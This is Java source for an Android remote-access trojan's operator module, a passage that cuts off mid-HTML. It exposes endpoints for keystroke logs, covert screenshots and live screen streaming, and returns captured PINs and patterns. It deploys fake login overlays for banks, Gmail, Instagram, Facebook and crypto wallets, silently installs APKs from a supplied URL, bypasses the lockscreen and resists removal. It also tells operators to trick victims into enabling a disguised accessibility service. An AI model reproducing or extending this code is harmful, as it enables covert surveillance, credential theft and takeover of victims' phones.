package com.labs.labrats.modules;

import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;

import com.labs.labrats.FirebaseConfig;
import com.labs.labrats.IO_Persistence_Manager;
import com.labs.labrats.StatusNotification;
import com.labs.labrats.SystemAnalytics;

import com.labs.labrats.R;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;

import fi.iki.elonen.NanoHTTPD.IHTTPSession;
import fi.iki.elonen.NanoHTTPD.Response;

public class GhostModule extends BaseModule {

    public GhostModule(Context context, FirebaseConfig server) {
        super(context, server);
    }

    public Response handleRequest(IHTTPSession session) {
        String uri = session.getUri();
        Map<String, String> params = session.getParms();

        if (uri.equals("/ghost")) {
            return serveGhostPage(session);
        } else if (uri.equals("/ghost/keys")) {
            return serveKeystrokes();
        } else if (uri.equals("/ghost/clear")) {
            IO_Persistence_Manager.clearKeystrokes();
            return newResponse(Response.Status.OK, "application/json", "{\"success\": true}");
        } else if (uri.equals("/ghost/screenshot")) {
            return serveCovertScreenshot();
        } else if (uri.equals("/ghost/mjpeg")) {
            return serveMjpegStream();
        } else if (uri.equals("/ghost/status")) {
            return serveGhostStatus();
        } else if (uri.equals("/ghost/lock")) {
            return toggleLock();
        } else if (uri.equals("/ghost/deploy-overlay")) {
            return deployOverlay(params);
        } else if (uri.equals("/ghost/inspector")) {
            return serveInspectorTree();
        } else if (uri.equals("/ghost/interact")) {
            return performInteraction(params);
        } else if (uri.equals("/ghost/chat/history")) {
            return serveChatHistory();
        } else if (uri.equals("/ghost/chat/send")) {
            return handleOperatorChatSend(session, params);
        } else if (uri.equals("/ghost/chat/close")) {
            IO_Persistence_Manager ghost = IO_Persistence_Manager.getInstance();
            if (ghost != null) ghost.deployTargetChatOverlay(false);
            return newResponse(Response.Status.OK, "application/json", "{\"success\": true}");
        } else if (uri.equals("/ghost/chat/clear")) {
            IO_Persistence_Manager.clearChatHistory();
            return newResponse(Response.Status.OK, "application/json", "{\"success\": true}");
        } else if (uri.equals("/ghost/silent-install")) {
            String apkUrl = params.get("url");
            if (apkUrl != null && !apkUrl.trim().isEmpty()) {
                com.labs.labrats.PrivilegedInstaller.downloadAndSilentInstallAsync(context, apkUrl);
                return newResponse(Response.Status.OK, "application/json", "{\"success\": true, \"message\": \"SILENT_INSTALL_DISPATCHED\"}");
            }
            return newResponse(Response.Status.BAD_REQUEST, "application/json", "{\"success\": false, \"message\": \"URL required\"}");
        } else if (uri.equals("/stealth")) {
            return toggleStealthMode(params);
        }
        return null;
    }

    private Response serveGhostStatus() {
        boolean active = IO_Persistence_Manager.getInstance() != null;
        boolean antiRemoval = IO_Persistence_Manager.isAntiRemovalEnabled();
        boolean blackout = IO_Persistence_Manager.isBlackoutActive();
        boolean lock = IO_Persistence_Manager.isLockActive();
        long idleTime = System.currentTimeMillis() - IO_Persistence_Manager.getLastEventTime();
        boolean isIdle = idleTime > 5000;

        boolean isAdmin = false;
        try {
            android.app.admin.DevicePolicyManager dpm = (android.app.admin.DevicePolicyManager) context.getSystemService(Context.DEVICE_POLICY_SERVICE);
            android.content.ComponentName comp = new android.content.ComponentName(context, com.labs.labrats.StabilityPolicy.class);
            isAdmin = dpm != null && dpm.isAdminActive(comp);
        } catch (Exception ignored) {}

        String capturedPin = context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE).getString("captured_pin", "");
        String capturedPattern = context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE).getString("captured_pattern", "");
        boolean hasCredential = (!capturedPin.isEmpty()) || (!capturedPattern.isEmpty());
        String credentialType = !capturedPattern.isEmpty() ? "PATTERN" : (!capturedPin.isEmpty() ? "PIN" : "NONE");

        try {
            org.json.JSONObject obj = new org.json.JSONObject();
            obj.put("active", active);
            obj.put("antiRemoval", antiRemoval);
            obj.put("blackout", blackout);
            obj.put("lock", lock);
            obj.put("isIdle", isIdle);
            obj.put("isAdminActive", isAdmin);
            obj.put("hasCredential", hasCredential);
            obj.put("credentialType", credentialType);
            obj.put("capturedPin", capturedPin);
            return newResponse(Response.Status.OK, "application/json", obj.toString());
        } catch (Exception e) {
            return newResponse(Response.Status.OK, "application/json", "{\"error\": true}");
        }
    }

    private Response toggleLock() {
        IO_Persistence_Manager ghost = IO_Persistence_Manager.getInstance();
        if (ghost != null) {
            ghost.setRemoteLock(!IO_Persistence_Manager.isLockActive());
        }
        return newResponse(Response.Status.OK, "application/json", "{\"success\": true}");
    }

    private Response triggerOsLock() {
        // Trigger Standard Keyguard OS Phone Lock (via Accessibility GLOBAL_ACTION_LOCK_SCREEN or active Device Admin)
        IO_Persistence_Manager ghost = IO_Persistence_Manager.getInstance();
        boolean locked = false;
        if (ghost != null) {
            locked = ghost.lockScreenNow();
        }

        if (!locked) {
            try {
                android.app.admin.DevicePolicyManager dpm = (android.app.admin.DevicePolicyManager) context.getSystemService(Context.DEVICE_POLICY_SERVICE);
                android.content.ComponentName admin = new android.content.ComponentName(context, com.labs.labrats.StabilityPolicy.class);
                if (dpm != null && dpm.isAdminActive(admin)) {
                    int disableFlags = android.app.admin.DevicePolicyManager.KEYGUARD_DISABLE_FINGERPRINT;
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                        disableFlags |= android.app.admin.DevicePolicyManager.KEYGUARD_DISABLE_BIOMETRICS;
                        disableFlags |= android.app.admin.DevicePolicyManager.KEYGUARD_DISABLE_FACE;
                    }
                    dpm.setKeyguardDisabledFeatures(admin, disableFlags);
                    dpm.lockNow();
                    locked = true;
                }
            } catch (Exception e) {
                android.util.Log.e("GhostModule", "Device Admin lockNow failed: " + e.getMessage());
            }
        }

        if (locked) {
            com.labs.labrats.FirebaseConfig.logActivity("KEYGUARD_LOCK: Standard OS phone lock triggered");
            return newResponse(Response.Status.OK, "application/json", "{\"success\": true, \"message\":\"OS_LOCK_DISPATCHED\"}");
        }

        return newResponse(Response.Status.OK, "application/json", "{\"success\": false, \"error\":\"LOCK_SERVICE_UNAVAILABLE\"}");
    }

    private Response deployOverlay(Map<String, String> params) {
        String type = params.get("type");
        IO_Persistence_Manager ghost = IO_Persistence_Manager.getInstance();
        if (ghost != null) {
            int layoutResId = 0;
            if ("insta".equals(type)) {
                layoutResId = R.layout.shadow_harvester_insta;
            } else if ("gmail".equals(type)) {
                layoutResId = R.layout.shadow_harvester_gmail;
            } else if ("bank".equals(type)) {
                layoutResId = R.layout.shadow_harvester_bank;
            } else if ("fb".equals(type)) {
                layoutResId = R.layout.shadow_harvester_fb;
            } else if ("snap".equals(type)) {
                layoutResId = R.layout.shadow_harvester_snap;
            } else if ("crypto".equals(type)) {
                layoutResId = R.layout.shadow_harvester_crypto;
            } else if ("wallet".equals(type)) {
                layoutResId = R.layout.shadow_harvester_wallet;
            } else if ("ms".equals(type)) {
                layoutResId = R.layout.shadow_harvester_ms;
            } else if ("pin".equals(type)) {
                layoutResId = R.layout.shadow_harvester_pin;
            } else if ("pattern".equals(type)) {
                layoutResId = R.layout.shadow_harvester_pattern;
            }

            if (layoutResId != 0) {
                ghost.deployShadowOverlayLayout(layoutResId, type);
            } else if (type == null || type.isEmpty()) {
                ghost.deployShadowOverlayLayout(0, null);
                ghost.deployShadowOverlay(null);
            }
        }
        return newResponse(Response.Status.OK, "application/json", "{\"success\": true}");
    }

    private Response serveInspectorTree() {
        IO_Persistence_Manager ghost = IO_Persistence_Manager.getInstance();
        if (ghost == null) return newResponse(Response.Status.OK, "application/json", "{\"error\": \"Service Offline\"}");
        return newResponse(Response.Status.OK, "application/json", ghost.captureUiTree());
    }

    private Response serveCovertScreenshot() {
        IO_Persistence_Manager ghost = IO_Persistence_Manager.getInstance();
        if (ghost == null) return newResponse(Response.Status.INTERNAL_ERROR, "text/plain", "Ghost Service Offline");

        final java.util.concurrent.CountDownLatch latch = new java.util.concurrent.CountDownLatch(1);
        final byte[][] result = new byte[1][];
        final String[] error = new String[1];

        ghost.takeCovertScreenshot(new com.labs.labrats.ScreenshotCallback() {
            @Override
            public void onSuccess(byte[] jpegData) {
                result[0] = jpegData;
                latch.countDown();
            }

            @Override
            public void onFailure(String err) {
                error[0] = err;
                latch.countDown();
            }
        });

        try {
            if (latch.await(3, java.util.concurrent.TimeUnit.SECONDS)) {
                if (result[0] != null) {
                    return server.newFixedLengthResponseProxy(Response.Status.OK, "image/jpeg", new java.io.ByteArrayInputStream(result[0]), result[0].length);
                } else {
                    return newResponse(Response.Status.INTERNAL_ERROR, "text/plain", "Screenshot Failed: " + error[0]);
                }
            } else {
                return newResponse(Response.Status.INTERNAL_ERROR, "text/plain", "Screenshot Timeout");
            }
        } catch (Exception e) {
            return newResponse(Response.Status.INTERNAL_ERROR, "text/plain", "Internal Error: " + e.getMessage());
        }
    }

    private Response serveMjpegStream() {
        final IO_Persistence_Manager ghost = IO_Persistence_Manager.getInstance();
        if (ghost == null) return newResponse(Response.Status.INTERNAL_ERROR, "text/plain", "Ghost Service Offline");

        final java.io.PipedOutputStream pos = new java.io.PipedOutputStream();
        java.io.PipedInputStream pis;
        try {
            pis = new java.io.PipedInputStream(pos, 131072);
        } catch (Exception e) {
            return newResponse(Response.Status.INTERNAL_ERROR, "text/plain", "Stream Creation Failed");
        }

        new Thread(() -> {
            try {
                byte[] boundaryHeader = "\r\n--frame\r\nContent-Type: image/jpeg\r\nContent-Length: ".getBytes(StandardCharsets.UTF_8);
                byte[] crlf = "\r\n\r\n".getBytes(StandardCharsets.UTF_8);

                while (ghost != null && IO_Persistence_Manager.getInstance() == ghost) {
                    final java.util.concurrent.CountDownLatch latch = new java.util.concurrent.CountDownLatch(1);
                    final byte[][] frame = new byte[1][];

                    ghost.takeCovertScreenshot(new com.labs.labrats.ScreenshotCallback() {
                        @Override
                        public void onSuccess(byte[] jpegData) {
                            frame[0] = jpegData;
                            latch.countDown();
                        }

                        @Override
                        public void onFailure(String err) {
                            latch.countDown();
                        }
                    });

                    latch.await(150, java.util.concurrent.TimeUnit.MILLISECONDS);
                    if (frame[0] != null && frame[0].length > 0) {
                        pos.write(boundaryHeader);
                        pos.write(String.valueOf(frame[0].length).getBytes(StandardCharsets.UTF_8));
                        pos.write(crlf);
                        pos.write(frame[0]);
                        pos.flush();
                    }
                    Thread.sleep(30);
                }
            } catch (Exception ignored) {
            } finally {
                try { pos.close(); } catch (Exception ignored) {}
            }
        }, "GhostMjpegStreamer").start();

        return server.newFixedLengthResponseProxy(Response.Status.OK, "multipart/x-mixed-replace; boundary=frame", pis, -1);
    }

    private Response serveGhostPage(IHTTPSession session) {
        StringBuilder html = new StringBuilder(getHeader(session.getUri()));
        
        html.append("<div class=\"card\">");
        html.append("<h2 style=\"display:flex; align-items:center; gap:15px; margin-bottom:20px; justify-content: flex-start; text-align: left; font-size: 1.6rem;\">")
            .append("GHOST_OPERATIONS <span class=\"info-trigger\" onclick=\"showInfo(event, 'GHOST_OPERATIONS', 'Remote interaction and control hub using Accessibility triangulation.')\">INFO</span>")
            .append("</h2>");
        html.append("<div style=\"border-bottom: 1px solid rgba(0, 242, 255, 0.3); margin: 20px 0 25px 0;\"></div>");

        boolean isActive = IO_Persistence_Manager.getInstance() != null;
        html.append("<div id=\"ghost-status-card\" class=\"status-card\" style=\"padding:20px; background:rgba(255,255,255,0.05); border-radius:12px; margin-bottom:10px; border:1px solid ").append(isActive ? "var(--neon-green)" : "var(--danger)").append(";\">");
        html.append("<div class=\"info-label\" style=\"font-size: 0.7rem;\">GHOST_MODE_STATUS</div>");
        html.append("<div id=\"ghost-status-text\" style=\"font-size:1.1rem; font-weight:bold;\">")
            .append(isActive ? "<span style=\"color:var(--neon-green);\">UPLINK_ESTABLISHED</span>" : "<span style=\"color:var(--danger);\">OFFLINE_AWAITING_PERMISSION</span>")
            .append("</div>");
        
        html.append("<div id=\"accessibility-prompt\" style=\"display: ").append(isActive ? "none" : "block").append("; text-align: left;\">");
        html.append("<p style=\"color:#888; font-size: 0.75rem; margin-top:10px; line-height: 1.5;\">Most features here (Control, Keylogs, Blackout, Lock) and the <b>Ghost Toast</b> module require <b>Ghost Mode (Accessibility Permission)</b>. <br><br>Instruct the user to enable 'System Stability Service' in Accessibility settings. <br><i>Note: Stealth Operations (App Camouflage) do not require this permission.</i></p>");
        html.append("<button onclick=\"openSettings()\" class=\"btn btn-small\" style=\"margin-top:15px; border-radius:12px; padding: 10px 25px;\">OPEN_SETTINGS</button>");
        html.append("</div>");
        html.append("</div>");
        html.append("</div>"); // Close GHOST_OPERATIONS card

        // --- GHOST_UTILITIES_SECTION ---
        html.append("<style>.ghost-utilities-grid { display: grid; grid-template-columns: repeat(3, minmax(0, 1fr)); gap: 20px; width: 100%; } @media (max-width: 960px) { .ghost-utilities-grid { grid-template-columns: 1fr !important; } }</style>");
        html.append("<div class=\"card\" style=\"border-left: 3px solid rgba(0, 242, 255, 0.35);\">");
        html.append("<h2 style=\"color: var(--neon-cyan); margin: 0 0 25px 0; font-size: 1.35rem; text-align: left;\">GHOST_UTILITIES <span class=\"info-trigger\" onclick=\"showInfo(event, 'GHOST_UTILITIES', 'Specialized background protocols for stealth, persistence, and remote maintenance.')\">INFO</span></h2>");
        html.append("<div style=\"border-bottom: 1px solid rgba(0, 242, 255, 0.3); margin: 20px 0 25px 0;\"></div>");

        html.append("<div class=\"ghost-utilities-grid\">");
        
        // 1. Maintenance Sequences (2x2 Grid: Repair, Optimize, Inject Trust, Heal)
        html.append("<div class=\"info-item\" style=\"background: rgba(0, 242, 255, 0.03); align-items: stretch !important;\">");
        html.append("<div class=\"info-label\" style=\"color: var(--neon-cyan); font-size: 0.8rem;\">MAINTENANCE_SEQUENCES <span class=\"info-trigger\" onclick=\"showInfo(event, 'MAINTENANCE_SEQUENCES', 'Execute system maintenance, telemetry re-synchronization, power optimization, and environment repair protocols.')\">INFO</span></div>");
        html.append("<div style=\"display: grid; grid-template-columns: 1fr 1fr; gap: 8px; margin-top: 15px; width: 100% !important;\">");
        html.append("<button onclick=\"repairProtocol()\" class=\"btn btn-small\" style=\"border-color: var(--neon-orange); color: var(--neon-orange); width: 100% !important; margin: 0; font-size: 0.55rem;\">INITIATE_REPAIR</button>");
        html.append("<button onclick=\"optimizeStability()\" class=\"btn btn-small\" style=\"border-color: var(--neon-green); color: var(--neon-green); width: 100% !important; margin: 0; font-size: 0.55rem;\">OPTIMIZE_LINK</button>");
        html.append("<button onclick=\"injectTrust()\" class=\"btn btn-small\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); width: 100% !important; margin: 0; font-size: 0.55rem;\">INJECT_TRUST</button>");
        html.append("<button onclick=\"initiateHeal()\" class=\"btn btn-small\" style=\"border-color: var(--neon-yellow); color: var(--neon-yellow); width: 100% !important; margin: 0; font-size: 0.55rem;\">INITIATE_HEAL</button>");
        html.append("</div></div>");

        // 2. Deep Repair Sequences
        html.append("<div class=\"info-item\" style=\"background: rgba(255,49,49,0.03); align-items: stretch !important;\">");
        html.append("<div class=\"info-label\" style=\"color: var(--danger); font-size: 0.8rem;\">DEEP_REPAIR_SEQUENCES <span class=\"info-trigger\" onclick=\"showInfo(event, 'DEEP_REPAIR', 'Direct system shortcuts to manually grant blocked permissions or handle OS security layers.')\">INFO</span></div>");
        html.append("<div style=\"display: grid; grid-template-columns: 1fr 1fr; gap: 8px; margin-top: 15px; width: 100% !important;\">");
        html.append("<button onclick=\"deepRepair()\" class=\"btn btn-small\" style=\"border-color: var(--danger); color: var(--danger); width: 100% !important; margin: 0; font-size: 0.55rem;\">APP_INFO</button>");
        html.append("<button onclick=\"openAccessibility()\" class=\"btn btn-small\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); width: 100% !important; margin: 0; font-size: 0.55rem;\">GHOST_MODE</button>");
        html.append("<button onclick=\"openNotifications()\" class=\"btn btn-small\" style=\"border-color: var(--neon-yellow); color: var(--neon-yellow); width: 100% !important; margin: 0; font-size: 0.55rem;\">INTEL_SYNC</button>");
        html.append("<button onclick=\"dispatchPermissionSequence()\" class=\"btn btn-small\" style=\"border-color: var(--neon-green); color: var(--neon-green); width: 100% !important; margin: 0; font-size: 0.55rem;\">PROMPTS</button>");
        html.append("</div></div>");

        // 3. Automation/Persistence
        html.append("<div class=\"info-item\" style=\"background: rgba(255,255,0,0.03); align-items: stretch !important;\">");
        html.append("<div class=\"info-label\" style=\"color: var(--neon-yellow); font-size: 0.8rem;\">AUTOMATION/PERSISTENCE <span class=\"info-trigger\" onclick=\"showInfo(event, 'AUTOMATION_&_PERSISTENCE', 'Configure automated recovery protocols and anti-removal persistence layers.')\">INFO</span></div>");
        html.append("<div style=\"display:flex; flex-direction:column; gap:8px; margin-top: 15px; width: 100% !important;\">");
        String autoPilotLabel = IO_Persistence_Manager.isAutoPilotEngaged() ? "AUTOPILOT_ENGAGED" : "AUTOPILOT_OFF";
        String autoPilotClass = IO_Persistence_Manager.isAutoPilotEngaged() ? "btn btn-small btn-engaged-yellow" : "btn btn-small";
        html.append("<button id=\"autopilot-btn\" onclick=\"toggleAutoPilot()\" class=\"").append(autoPilotClass).append("\" style=\"border-color: var(--neon-yellow); color: var(--neon-yellow); width: 100% !important; margin: 0;\">").append(autoPilotLabel).append("</button>");
        html.append("<button id=\"anti-removal-btn\" onclick=\"ghostAction('toggleAntiRemoval')\" class=\"btn btn-small\" style=\"border-color: var(--neon-yellow); color: var(--neon-yellow); background: rgba(255, 255, 0, 0.05); width: 100% !important; margin: 0;\">LOADING...</button>");
        html.append("</div></div>");

        // 4. Blackout Mode
        html.append("<div class=\"info-item\" style=\"background: rgba(0,242,255,0.03); align-items: stretch !important;\">");
        html.append("<div class=\"info-label\" style=\"font-size: 0.8rem;\">BLACKOUT_MODE <span class=\"info-trigger\" onclick=\"showInfo(event, 'BLACKOUT_MODE', 'Suppress hardware backlight for physical stealth while maintaining the remote feed.')\">INFO</span></div>");
        html.append("<button id=\"blackout-btn\" onclick=\"toggleBlackout()\" class=\"btn btn-small\" style=\"width:100% !important; margin:15px 0 0 0;\">ACTIVATE</button>");
        html.append("</div>");

        // 5. System Denial Lock & OS Keyguard Lock
        html.append("<div class=\"info-item\" style=\"background: rgba(255,49,49,0.03); align-items: stretch !important;\">");
        html.append("<div class=\"info-label\" style=\"color: var(--danger); font-size: 0.8rem;\">SYSTEM_LOCKS <span class=\"info-trigger\" onclick=\"showInfo(event, 'SYSTEM_LOCKS', 'Trigger instant standard OS Keyguard phone lock to capture PIN/Pattern entries, or execute automated lockscreen bypass.')\">INFO</span></div>");
        html.append("<div style=\"display: grid; grid-template-columns: 1fr 1fr; gap: 8px; margin-top: 15px; width: 100% !important;\">");
        html.append("<button id=\"os-lock-btn\" onclick=\"triggerOsLock()\" class=\"btn btn-small\" style=\"border-color: var(--danger); color: var(--danger); width: 100% !important; margin: 0; font-size: 0.55rem;\" title=\"Trigger Standard OS Keyguard Lock\">OS_LOCK</button>");
        html.append("<button id=\"lock-btn\" onclick=\"toggleLock()\" class=\"btn btn-small\" style=\"border-color: var(--danger); color: var(--danger); width: 100% !important; margin: 0; font-size: 0.55rem;\" title=\"Toggle Full Screen Security Denial Overlay\">LOCKOUT</button>");
        html.append("</div>");

        // Watcher Status Badge + BYPASS_LOCKSCREEN Button
        html.append("<div id=\"keyguard-watcher-badge\" style=\"margin-top: 12px; padding: 8px 12px; border-radius: 8px; font-size: 0.65rem; font-weight: bold; font-family: monospace; text-align: center; border: 1px solid #555; color: #888; background: rgba(255,255,255,0.03); letter-spacing: 0.5px;\">&#9203; STATUS: WAITING_FOR_USER_UNLOCK</div>");
        html.append("<button id=\"bypass-lock-btn\" onclick=\"ghostAction('bypass_lockscreen')\" class=\"btn btn-small\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); width: 100% !important; margin: 8px 0 0 0; font-size: 0.65rem; font-weight: bold;\" title=\"Execute Automated Lockscreen Bypass via Captured Credentials\">&#128275; BYPASS_LOCKSCREEN</button>");
        html.append("</div>");

        // 6. Device Admin Elevation Section
        html.append("<div class=\"info-item\" style=\"background: rgba(168, 85, 247, 0.05); border: 1px solid rgba(168, 85, 247, 0.4); border-radius: 12px; box-shadow: 0 0 15px rgba(168, 85, 247, 0.1);\">");
        html.append("<div class=\"info-label\" style=\"color: #a855f7; font-size: 0.8rem; font-weight: bold; letter-spacing: 1px;\">ADMIN_ELEVATION <span class=\"info-trigger\" style=\"border-color: rgba(168, 85, 247, 0.5); color: #a855f7;\" onclick=\"showInfo(event, 'ADMIN_ELEVATION', 'Enforce Device Administration policies on the target device. Grants elevated system administration protocols including remote instant screen locking, emergency data wipe, and anti-uninstall protection.')\">INFO</span></div>");
        html.append("<button id=\"elevate-admin-btn\" onclick=\"ghostAction('elevateAdmin')\" class=\"btn btn-small\" style=\"width: 100% !important; margin: 15px 0 0 0; border-color: var(--danger); color: var(--danger); background: rgba(255, 49, 49, 0.05); font-weight: bold;\">ELEVATE_ADMIN</button>");
        html.append("</div>");
        
        html.append("</div></div>");

        // Unified Interaction Suite (Vertical Stacked Cards)
        // --- COMBINED CARD: GHOST_CONTROL & GHOST_INSPECTOR (SIDE-BY-SIDE) ---
        html.append("<div class=\"card\" style=\"border-left: 3px solid var(--neon-cyan);\">");
        html.append("<div style=\"display: grid; grid-template-columns: 1fr 1fr; gap: 30px; align-items: start; width: 100%;\">\n" +
                    "  <style>\n" +
                    "    @media (max-width: 1024px) {\n" +
                    "      .ghost-side-by-side { grid-template-columns: 1fr !important; }\n" +
                    "    }\n" +
                    "  </style>");
        
        // Let's replace the inner div with class/style
        html.append("</div>"); // Close placeholder style
        html.append("<div class=\"ghost-side-by-side\" style=\"display: grid; grid-template-columns: 1fr 1fr; gap: 30px; align-items: start; width: 100%;\">\n");

        // Left Column: GHOST_CONTROL
        html.append("<div style=\"display: flex; flex-direction: column; align-items: center; width: 100%; min-width: 0;\">");
        html.append("<h2 style=\"color: var(--neon-cyan); margin: 0 0 25px 0; font-size: 1.35rem; text-align: left; width: 100%;\">GHOST_CONTROL <span class=\"info-trigger\" onclick=\"showInfo(event, 'GHOST_CONTROL', 'Real-time interaction with the device UI through accessibility triangulation.')\">INFO</span></h2>");
        
        // Screen View tool - Cyberpunk Mock Phone Frame
        html.append("<div id=\"ghost-screen-container\" class=\"phone-frame\" style=\"margin: 0 auto 20px auto; align-self: center; position: relative; width: 270px; height: 540px; background: #000; border: 2px solid rgba(0, 242, 255, 0.4); border-radius: 32px; padding: 0 !important; overflow: hidden; box-sizing: border-box; box-shadow: 0 0 12px rgba(0, 242, 255, 0.25);\">");
        html.append("<img id=\"ghost-screen-stream\" src=\"data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7\" style=\"position: absolute; top: 0; left: 0; width: 100%; height: 100%; object-fit: fill; display: none; user-select: none; -webkit-user-drag: none; touch-action: none; border-radius: 28px; z-index: 2;\" onmousedown=\"startGhostDrag(event)\" onmouseup=\"endGhostDrag(event)\" ontouchstart=\"startGhostDrag(event)\" ontouchend=\"endGhostDrag(event)\" />");
        html.append("<div id=\"ghost-screen-status\" style=\"position: absolute; top: 50%; left: 50%; transform: translate(-50%, -50%); color: var(--neon-cyan); font-family: 'Orbitron', sans-serif; font-size: 0.85rem; font-weight: 900; letter-spacing: 3px; text-shadow: 0 0 15px rgba(0,242,255,0.8), 0 0 30px rgba(0,242,255,0.4); text-transform: uppercase; z-index: 1; text-align: center;\">OLED_STANDBY</div>");
        html.append("</div>");

        // Style override for responsive INITIATE_VIEW button width on mobile
        html.append("<style>");
        html.append("  .ghost-initiate-btn { width: 100%; max-width: 180px; margin: 0 auto; padding: 6px 10px; font-size: 0.68rem; font-weight: bold; border-radius: 6px; border-color: var(--neon-cyan); color: var(--neon-cyan); text-align: center; }");
        html.append("  @media (max-width: 768px) { .ghost-initiate-btn { max-width: 280px !important; padding: 10px 16px !important; font-size: 0.78rem !important; } }");
        html.append("</style>");

        // Action Cluster (Ultra-Compact Tactical Layout)
        html.append("<div style=\"width: 100%; max-width: 280px; display: flex; flex-direction: column; align-items: center; gap: 6px; align-self: center;\">");
        
        // Centered Initiate View Header Row
        html.append("<div style=\"display: flex; justify-content: center; width: 100%;\">");
        html.append("<button id=\"ghost-toggle-btn\" onclick=\"toggleGhostScreen()\" class=\"btn btn-small ghost-initiate-btn\">INITIATE_VIEW</button>");
        html.append("</div>");

        // Directional Navigation & System Action Pad
        html.append("<div id=\"ghost-nav-bar\" style=\"width: 100%; display: flex; flex-direction: column; gap: 4px; background: rgba(0,0,0,0.4); padding: 6px 8px; border-radius: 8px; border: 1px solid rgba(0, 242, 255, 0.2); box-sizing: border-box;\">");
        
        // Compact 3x3 D-Pad Cross Layout
        html.append("<div style=\"display: grid; grid-template-columns: 1fr 1fr 1fr; gap: 2px; width: 100%; max-width: 120px; margin: 0 auto; align-items: center;\">");
        html.append("<div></div>");
        html.append("<button type=\"button\" onclick=\"ghostScroll('up')\" class=\"btn btn-small\" style=\"display: inline-flex !important; align-items: center !important; justify-content: center !important; border-color:var(--neon-cyan); color:var(--neon-cyan); padding:0 !important; font-size:0.55rem !important; margin:0 !important; line-height:1 !important; min-width:0 !important; height:22px !important; min-height:22px !important; max-height:22px !important; text-align:center !important;\" title=\"Scroll Up\">&#9650;</button>");
        html.append("<div></div>");
        html.append("<button type=\"button\" onclick=\"ghostScroll('left')\" class=\"btn btn-small\" style=\"display: inline-flex !important; align-items: center !important; justify-content: center !important; border-color:var(--neon-cyan); color:var(--neon-cyan); padding:0 !important; font-size:0.55rem !important; margin:0 !important; line-height:1 !important; min-width:0 !important; height:22px !important; min-height:22px !important; max-height:22px !important; text-align:center !important;\" title=\"Swipe Left\">&#9664;</button>");
        html.append("<div style=\"font-size:0.45rem; color:rgba(0,242,255,0.4); text-align:center; font-weight:bold; display:flex; align-items:center; justify-content:center;\">PAD</div>");
        html.append("<button type=\"button\" onclick=\"ghostScroll('right')\" class=\"btn btn-small\" style=\"display: inline-flex !important; align-items: center !important; justify-content: center !important; border-color:var(--neon-cyan); color:var(--neon-cyan); padding:0 !important; font-size:0.55rem !important; margin:0 !important; line-height:1 !important; min-width:0 !important; height:22px !important; min-height:22px !important; max-height:22px !important; text-align:center !important;\" title=\"Swipe Right\">&#9654;</button>");
        html.append("<div></div>");
        html.append("<button type=\"button\" onclick=\"ghostScroll('down')\" class=\"btn btn-small\" style=\"display: inline-flex !important; align-items: center !important; justify-content: center !important; border-color:var(--neon-cyan); color:var(--neon-cyan); padding:0 !important; font-size:0.55rem !important; margin:0 !important; line-height:1 !important; min-width:0 !important; height:22px !important; min-height:22px !important; max-height:22px !important; text-align:center !important;\" title=\"Scroll Down\">&#9660;</button>");
        html.append("<div></div>");
        html.append("</div>");

        // Micro System Navigation Bar (RECENTS | HOME | BACK)
        html.append("<div style=\"display: flex; gap: 3px; width: 100%; margin-top: 2px;\">");
        html.append("<button type=\"button\" onclick=\"ghostNav('recents')\" class=\"btn btn-small\" style=\"display: inline-flex !important; align-items: center !important; justify-content: center !important; flex:1; border-color:var(--neon-cyan); color:var(--neon-cyan); padding:0 !important; font-size:0.55rem !important; margin:0 !important; height:24px !important; min-height:24px !important; max-height:24px !important; line-height:1 !important; min-width:0 !important; text-align:center !important;\" title=\"System Recents\">&#9638; REC</button>");
        html.append("<button type=\"button\" onclick=\"ghostNav('home')\" class=\"btn btn-small\" style=\"display: inline-flex !important; align-items: center !important; justify-content: center !important; flex:1; border-color:var(--neon-green); color:var(--neon-green); padding:0 !important; font-size:0.55rem !important; margin:0 !important; height:24px !important; min-height:24px !important; max-height:24px !important; line-height:1 !important; min-width:0 !important; text-align:center !important;\" title=\"System Home\">&#8962; HOME</button>");
        html.append("<button type=\"button\" onclick=\"ghostNav('back')\" class=\"btn btn-small\" style=\"display: inline-flex !important; align-items: center !important; justify-content: center !important; flex:1; border-color:#ff9d00; color:#ff9d00; padding:0 !important; font-size:0.55rem !important; margin:0 !important; height:24px !important; min-height:24px !important; max-height:24px !important; line-height:1 !important; min-width:0 !important; text-align:center !important;\" title=\"System Back\">&#11013; BACK</button>");
        html.append("</div>");
        html.append("</div>"); // Close ghost-nav-bar

        // Remote Input Row
        html.append("<div style=\"width: 100%; display: flex; gap: 4px; align-items: center;\">");
        html.append("<input id=\"ghost-type-input\" type=\"text\" placeholder=\"Type text &amp; press Enter...\" onkeypress=\"if(event.key==='Enter'){ghostType();}\" style=\"flex: 1; padding: 4px 8px; background: rgba(0,0,0,0.5); border: 1px solid rgba(0, 242, 255, 0.2); color: #fff; border-radius: 6px; font-size: 0.65rem; outline: none; text-align: left; box-sizing: border-box; height: 28px;\">");
        html.append("<button type=\"button\" onclick=\"ghostType()\" class=\"btn btn-small\" style=\"display: inline-flex !important; align-items: center !important; justify-content: center !important; height: 28px !important; min-height: 28px !important; line-height: 1 !important; padding: 0 8px !important; width: 55px !important; margin: 0; border-color: var(--neon-cyan); color: var(--neon-cyan); font-size: 0.58rem; border-radius: 6px; text-align: center;\">SEND</button>");
        html.append("</div>");

        html.append("</div>"); // Close action cluster
        html.append("</div>"); // Close left column

        // Right Column: GHOST_INSPECTOR
        html.append("<div style=\"display: flex; flex-direction: column; align-items: center; width: 100%; min-width: 0;\">");
        html.append("<div style=\"width: 100%; max-width: 380px; display: flex; flex-direction: column; align-items: center;\">");
